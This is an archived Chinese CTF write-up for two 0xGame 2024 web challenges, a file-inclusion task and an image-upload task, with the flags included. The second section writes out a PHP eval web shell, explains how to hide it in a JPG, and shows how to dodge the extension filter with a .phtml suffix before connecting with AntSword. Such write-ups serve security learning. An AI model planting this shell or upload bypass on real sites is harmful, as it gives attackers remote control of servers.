---
title: 0xGame 2024-Web-Week 2
author: seandictionary
blog_name: SeanBlog
blog_url: https://seandictionary.top/
source_url: https://seandictionary.top/articles/0xgame-2024-web-week-2
published_at: '2024-10-20'
archived_at: '2026-12-29'
category: 10-ctf-writeups
tags:
- 0xGame
- Web
- WriteUp
summary: \ Week 2\ hello\ include 进去后显示要查看源代码，尝试地址栏进入index.php发现没有区别 进入index.phps看见源代码 发现两个php文件 hello.php没有用，进入phpinfo.php文件
  进入后Ctrl+F搜索flag，找到flag所在地址 ! /uploads/artic
license: 版权归原作者所有
content_hash: sha256:eea12dfb8018a6f6905c69c0e79fcfd2495ee96f7b12b244f4832804d56ccb97
---

> **原文标题**：0xGame 2024-Web-Week 2
> **作者 / 博客**：seandictionary（[SeanBlog](https://seandictionary.top/)）
> **原文链接**：<https://seandictionary.top/articles/0xgame-2024-web-week-2>
> **发布日期**：2024-10-20 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

## [Week 2] hello_include

- 进去后显示要查看源代码，尝试地址栏进入index.php发现没有区别
- 进入index.phps看见源代码
- 发现两个php文件
- hello.php没有用，进入phpinfo.php文件
- 进入后Ctrl+F搜索flag，找到flag所在地址

![](./images/01.webp)

- 返回原网页，能发现源代码存在POST
- 发送f1Ie=/s3cr3t/f14g
- 回显得到0xgame{4fdbe53f-53c0-4b04-966a-13fd3c9b9f2e}

## [Week 2] picture

- 图床可以上传图片马留作后门
- 新建php文件`<?php @eval($_POST['attack']);?>`
- 和一个jpg文件合并，可以用控制台，也可以直接16进制打开末尾添加
- 然后上传，用BurpSuite抓包，修改请求包中文件后缀名
- 这里猜测是有正则匹配，用来筛选后缀名中是否包含php
- 所以将后缀名改为phtml
- 然后将url复制到蚁剑，密码为attack
- 成功连接
- 到网站根目录浏览flag文件
- 0xgame{fab7eb4b-7cba-49f9-b45c-29223be0a089}
